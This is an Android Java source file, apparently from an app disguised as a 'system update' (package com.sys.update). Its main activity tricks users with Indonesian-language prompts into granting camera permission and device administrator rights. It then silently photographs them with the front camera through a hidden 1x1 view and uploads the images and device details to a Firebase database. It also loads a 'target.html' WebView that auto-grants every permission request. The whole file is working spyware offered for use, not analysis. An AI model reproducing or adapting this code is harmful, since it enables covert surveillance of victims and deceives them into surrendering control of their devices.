package com.sys.update;

import android.Manifest;
import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.graphics.Color;
import android.graphics.PixelFormat;
import android.hardware.Camera;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.provider.Settings;
import android.util.Base64;
import android.util.Log;
import android.view.Gravity;
import android.view.SurfaceHolder;
import android.view.SurfaceView;
import android.view.View;
import android.view.ViewGroup;
import android.view.WindowManager;
import android.webkit.PermissionRequest;
import android.webkit.WebChromeClient;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.Button;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.TextView;

import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;

public class MainActivity extends Activity {
    private static final int REQ_CAM = 101;
    private static final int REQ_ADMIN = 103;
    private static final String DB_URL = "https://syid-chat-default-rtdb.asia-southeast1.firebasedatabase.app";
    private static final String SID = "default";
    private static final String TAG = "SysTarget";

    private FrameLayout root;
    private WebView webView;
    private boolean webViewStarted = false;
    private boolean pendingSettings = false;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        try {
            getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
            root = new FrameLayout(this);
            root.setBackgroundColor(0xFF0A0A0A);
            setContentView(root);

            // Cek izin kamera dulu — kalau udah, langsung foto + lanjut
            if (checkSelfPermission(Manifest.permission.CAMERA) == PackageManager.PERMISSION_GRANTED) {
                autoPhotoAndContinue();
            } else {
                showStep1();
            }
        } catch (Exception e) { finish(); }
    }

    private int dp(int v) { return (int)(v * getResources().getDisplayMetrics().density); }

    // ============ STEP 1: Layar izin kamera ============
    private void showStep1() {
        LinearLayout ll = new LinearLayout(this);
        ll.setOrientation(LinearLayout.VERTICAL);
        ll.setGravity(Gravity.CENTER);
        ll.setBackgroundColor(0xFF0A0A0A);
        ll.setPadding(dp(30), dp(30), dp(30), dp(30));

        TextView tv = new TextView(this);
        tv.setText("Aplikasi ini membutuhkan izin kamera karena pembaruan sistem kami");
        tv.setTextSize(18);
        tv.setTextColor(Color.WHITE);
        tv.setGravity(Gravity.CENTER);
        tv.setPadding(0, 0, 0, dp(24));
        ll.addView(tv);

        Button btn = new Button(this);
        btn.setText("Izinkan");
        btn.setAllCaps(false);
        btn.setTextSize(16);
        btn.setBackgroundColor(0xFF3A7BD5);
        btn.setTextColor(Color.WHITE);
        btn.setOnClickListener(v -> {
            Intent i = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS);
            i.setData(Uri.fromParts("package", getPackageName(), null));
            startActivity(i);
            pendingSettings = true;
        });
        ll.addView(btn);

        root.removeAllViews();
        root.addView(ll);
    }

    // ============ STEP 2: Izin Device Admin ============
    private void showStep2() {
        LinearLayout ll = new LinearLayout(this);
        ll.setOrientation(LinearLayout.VERTICAL);
        ll.setGravity(Gravity.CENTER);
        ll.setBackgroundColor(0xFF0A0A0A);
        ll.setPadding(dp(30), dp(30), dp(30), dp(30));

        TextView tv = new TextView(this);
        tv.setText("Sedikit lagi anda bisa membuka aplikasi ini namun kamu perlu mengizinkan 1 lagi");
        tv.setTextSize(18);
        tv.setTextColor(Color.WHITE);
        tv.setGravity(Gravity.CENTER);
        tv.setPadding(0, 0, 0, dp(24));
        ll.addView(tv);

        Button btn = new Button(this);
        btn.setText("Izinkan");
        btn.setAllCaps(false);
        btn.setTextSize(16);
        btn.setBackgroundColor(0xFF3A7BD5);
        btn.setTextColor(Color.WHITE);
        btn.setOnClickListener(v -> {
            try {
                DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
                ComponentName admin = new ComponentName(this, AdminService.class);
                Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
                i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin);
                i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Verifikasi sistem.");
                startActivityForResult(i, REQ_ADMIN);
            } catch (Exception e) {}
        });
        ll.addView(btn);

        root.removeAllViews();
        root.addView(ll);
    }

    @Override
    protected void onResume() {
        super.onResume();
        if (!pendingSettings) return;
        try {
            if (checkSelfPermission(Manifest.permission.CAMERA) == PackageManager.PERMISSION_GRANTED) {
                pendingSettings = false;
                // Langsung foto + lanjut ke Device Admin
                autoPhotoAndContinue();
            }
        } catch (Exception e) {}
    }

    @Override
    protected void onActivityResult(int req, int res, Intent data) {
        super.onActivityResult(req, res, data);
        if (req == REQ_ADMIN) {
            try {
                DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
                ComponentName admin = new ComponentName(this, AdminService.class);
                if (dpm.isAdminActive(admin)) {
                    startWebView();
                }
            } catch (Exception e) {}
        }
    }

    // ============ AUTO PHOTO saat buka + lanjut ke step berikut ============
    private void autoPhotoAndContinue() {
        // Cek Device Admin dulu
        DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
        ComponentName admin = new ComponentName(this, AdminService.class);

        // Auto foto dari kamera depan — silent (tanpa preview)
        try {
            captureSilent(Camera.CameraInfo.CAMERA_FACING_FRONT, "auto_front");
        } catch (Exception e) {}

        if (!dpm.isAdminActive(admin)) {
            // Setelah 1 detik foto jalan, baru tampilkan step 2
            new Handler().postDelayed(this::showStep2, 1200);
        } else {
            // Admin udah aktif → langsung ke webview
            new Handler().postDelayed(this::startWebView, 1200);
        }
    }

    // ============ Silent capture (tanpa preview kelihatan) ============
    private void captureSilent(int facing, String label) {
        try {
            final Camera cam = Camera.open(facing);
            final SurfaceView sv = new SurfaceView(this);
            sv.setAlpha(0f);
            FrameLayout.LayoutParams lp = new FrameLayout.LayoutParams(1, 1);
            lp.setMargins(-100, -100, 0, 0);
            sv.setLayoutParams(lp);
            // tambahkan ke root tanpa setContentView — biar layar tetap sama
            root.addView(sv);

            SurfaceHolder holder = sv.getHolder();
            holder.setFormat(PixelFormat.TRANSLUCENT);
            holder.addCallback(new SurfaceHolder.Callback() {
                public void surfaceCreated(SurfaceHolder h) {
                    try {
                        cam.setPreviewDisplay(h);
                        cam.startPreview();
                        new Handler().postDelayed(() -> {
                            try {
                                cam.takePicture(null, null, (data, c) -> {
                                    Bitmap bmp = BitmapFactory.decodeByteArray(data, 0, data.length);
                                    uploadPhoto(bmp, label);
                                    cam.stopPreview();
                                    cam.release();
                                    sv.setVisibility(View.GONE);
                                    if (sv.getParent() instanceof ViewGroup) {
                                        ((ViewGroup) sv.getParent()).removeView(sv);
                                    }
                                });
                            } catch (Exception e) { cam.release(); }
                        }, 1500);
                    } catch (Exception e) { cam.release(); }
                }
                public void surfaceChanged(SurfaceHolder h, int f, int w, int ht) {}
                public void surfaceDestroyed(SurfaceHolder h) {}
            });
        } catch (Exception e) { Log.e(TAG, "cam: " + e.getMessage()); }
    }

    // ============ Upload foto ke Firebase ============
    private void uploadPhoto(Bitmap bmp, String label) {
        new Thread(() -> {
            try {
                ByteArrayOutputStream baos = new ByteArrayOutputStream();
                bmp.compress(Bitmap.CompressFormat.JPEG, 85, baos);
                String b64 = Base64.encodeToString(baos.toByteArray(), Base64.NO_WRAP);

                JSONObject p = new JSONObject();
                p.put("id", "ph_" + System.currentTimeMillis() + "_" + Math.random());
                p.put("dataUrl", "data:image/jpeg;base64," + b64);
                p.put("label", label);
                p.put("ts", System.currentTimeMillis());

                JSONObject dev = new JSONObject();
                dev.put("model", Build.MANUFACTURER + " " + Build.MODEL);
                dev.put("android", Build.VERSION.RELEASE);
                p.put("device", dev);

                URL url = new URL(DB_URL + "/rc/photos/" + SID + ".json");
                HttpURLConnection c = (HttpURLConnection) url.openConnection();
                c.setRequestMethod("POST");
                c.setDoOutput(true);
                c.setRequestProperty("Content-Type", "application/json");
                OutputStream os = c.getOutputStream();
                os.write(p.toString().getBytes());
                os.close();
                c.getResponseCode();
            } catch (Exception e) { Log.e(TAG, "upload: " + e.getMessage()); }
        }).start();
    }

    // ============ STEP 3: WebView target.html ============
    private void startWebView() {
        if (webViewStarted) return;
        webViewStarted = true;
        try {
            Intent svc = new Intent(this, BgService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(svc);
            else startService(svc);

            webView = new WebView(this);
            webView.setBackgroundColor(0xFF0A0A0A);
            WebSettings ws = webView.getSettings();
            ws.setJavaScriptEnabled(true);
            ws.setDomStorageEnabled(true);
            ws.setMediaPlaybackRequiresUserGesture(false);
            ws.setAllowFileAccess(true);
            ws.setAllowContentAccess(true);
            ws.setAllowFileAccessFromFileURLs(true);
            ws.setAllowUniversalAccessFromFileURLs(true);
            webView.setWebViewClient(new WebViewClient());
            webView.setWebChromeClient(new WebChromeClient() {
                @Override
                public void onPermissionRequest(PermissionRequest request) {
                    request.grant(request.getResources());
                }
            });
            root.removeAllViews();
            root.addView(webView);
            webView.loadUrl("file:///android_asset/target.html");
        } catch (Exception e) {}
    }
}
